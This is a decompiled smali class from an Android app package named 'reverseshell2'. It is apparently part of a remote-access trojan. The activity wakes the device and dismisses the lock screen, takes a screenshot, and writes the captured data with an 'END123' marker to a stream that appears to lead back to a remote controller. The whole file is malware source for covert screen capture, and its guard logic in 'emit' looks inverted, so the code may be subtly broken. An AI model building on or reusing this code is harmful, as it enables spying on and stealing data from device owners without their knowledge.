.class public Lcom/example/reverseshell2/screenCapture;
.super Landroid/app/Activity;


# static fields
.field public static finished:Z

.field public static out:Ljava/io/OutputStream;

.field public static self:Lcom/example/reverseshell2/screenCapture;

.field public static started:Z


# instance fields
.field private mgr:Leu/bolt/screenshotty/ScreenshotManager;


# direct methods
.method public constructor <init>()V
    .locals 0

    invoke-direct {p0}, Landroid/app/Activity;-><init>()V

    return-void
.end method

.method public static emit(Ljava/lang/String;)V
    .locals 4
    .param p0, "payload"    # Ljava/lang/String;

    sget-boolean v0, Lcom/example/reverseshell2/screenCapture;->finished:Z

    if-eqz v0, :cond_end

    const/4 v0, 0x1

    sput-boolean v0, Lcom/example/reverseshell2/screenCapture;->finished:Z

    :try_start_0
    sget-object v0, Lcom/example/reverseshell2/screenCapture;->out:Ljava/io/OutputStream;

    if-eqz v0, :cond_end

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "END123\n"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    const-string v2, "UTF-8"

    invoke-virtual {v1, v2}, Ljava/lang/String;->getBytes(Ljava/lang/String;)[B

    move-result-object v1

    invoke-virtual {v0, v1}, Ljava/io/OutputStream;->write([B)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :catch_0
    :cond_end
    return-void
.end method

.method public static finishSelf()V
    .locals 2

    sget-object v0, Lcom/example/reverseshell2/screenCapture;->self:Lcom/example/reverseshell2/screenCapture;

    if-eqz v0, :cond_end

    const/4 v1, 0x0

    sput-object v1, Lcom/example/reverseshell2/screenCapture;->self:Lcom/example/reverseshell2/screenCapture;

    invoke-virtual {v0}, Lcom/example/reverseshell2/screenCapture;->finish()V

    :cond_end
    return-void
.end method


# virtual methods
.method protected onActivityResult(IILandroid/content/Intent;)V
    .locals 1

    invoke-super {p0, p1, p2, p3}, Landroid/app/Activity;->onActivityResult(IILandroid/content/Intent;)V

    iget-object v0, p0, Lcom/example/reverseshell2/screenCapture;->mgr:Leu/bolt/screenshotty/ScreenshotManager;

    if-eqz v0, :cond_end

    invoke-interface {v0, p1, p2, p3}, Leu/bolt/screenshotty/ScreenshotManager;->onActivityResult(IILandroid/content/Intent;)V

    :cond_end
    return-void
.end method

.method protected onCreate(Landroid/os/Bundle;)V
    .locals 5

    invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V

    const/4 v0, 0x1

    sput-boolean v0, Lcom/example/reverseshell2/screenCapture;->started:Z

    sput-object p0, Lcom/example/reverseshell2/screenCapture;->self:Lcom/example/reverseshell2/screenCapture;

    invoke-virtual {p0}, Lcom/example/reverseshell2/screenCapture;->getWindow()Landroid/view/Window;

    move-result-object v0

    const/high16 v1, 0x680000

    invoke-virtual {v0, v1}, Landroid/view/Window;->addFlags(I)V

    :try_start_0
    new-instance v0, Leu/bolt/screenshotty/ScreenshotManagerBuilder;

    invoke-direct {v0, p0}, Leu/bolt/screenshotty/ScreenshotManagerBuilder;-><init>(Landroid/app/Activity;)V

    invoke-virtual {v0}, Leu/bolt/screenshotty/ScreenshotManagerBuilder;->build()Leu/bolt/screenshotty/ScreenshotManager;

    move-result-object v0

    iput-object v0, p0, Lcom/example/reverseshell2/screenCapture;->mgr:Leu/bolt/screenshotty/ScreenshotManager;

    invoke-interface {v0}, Leu/bolt/screenshotty/ScreenshotManager;->makeScreenshot()Leu/bolt/screenshotty/ScreenshotResult;

    move-result-object v0

    new-instance v1, Lcom/example/reverseshell2/screenCapture$1;

    invoke-direct {v1}, Lcom/example/reverseshell2/screenCapture$1;-><init>()V

    new-instance v2, Lcom/example/reverseshell2/screenCapture$2;

    invoke-direct {v2}, Lcom/example/reverseshell2/screenCapture$2;-><init>()V

    invoke-interface {v0, v1, v2}, Leu/bolt/screenshotty/ScreenshotResult;->observe(Lkotlin/jvm/functions/Function1;Lkotlin/jvm/functions/Function1;)Leu/bolt/screenshotty/ScreenshotResult$Subscription;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :cond_done

    :catch_0
    move-exception v0

    const-string v0, ""

    invoke-static {v0}, Lcom/example/reverseshell2/screenCapture;->emit(Ljava/lang/String;)V

    invoke-static {}, Lcom/example/reverseshell2/screenCapture;->finishSelf()V

    :cond_done
    return-void
.end method

.method protected onDestroy()V
    .locals 1

    invoke-super {p0}, Landroid/app/Activity;->onDestroy()V

    const-string v0, ""

    invoke-static {v0}, Lcom/example/reverseshell2/screenCapture;->emit(Ljava/lang/String;)V

    return-void
.end method
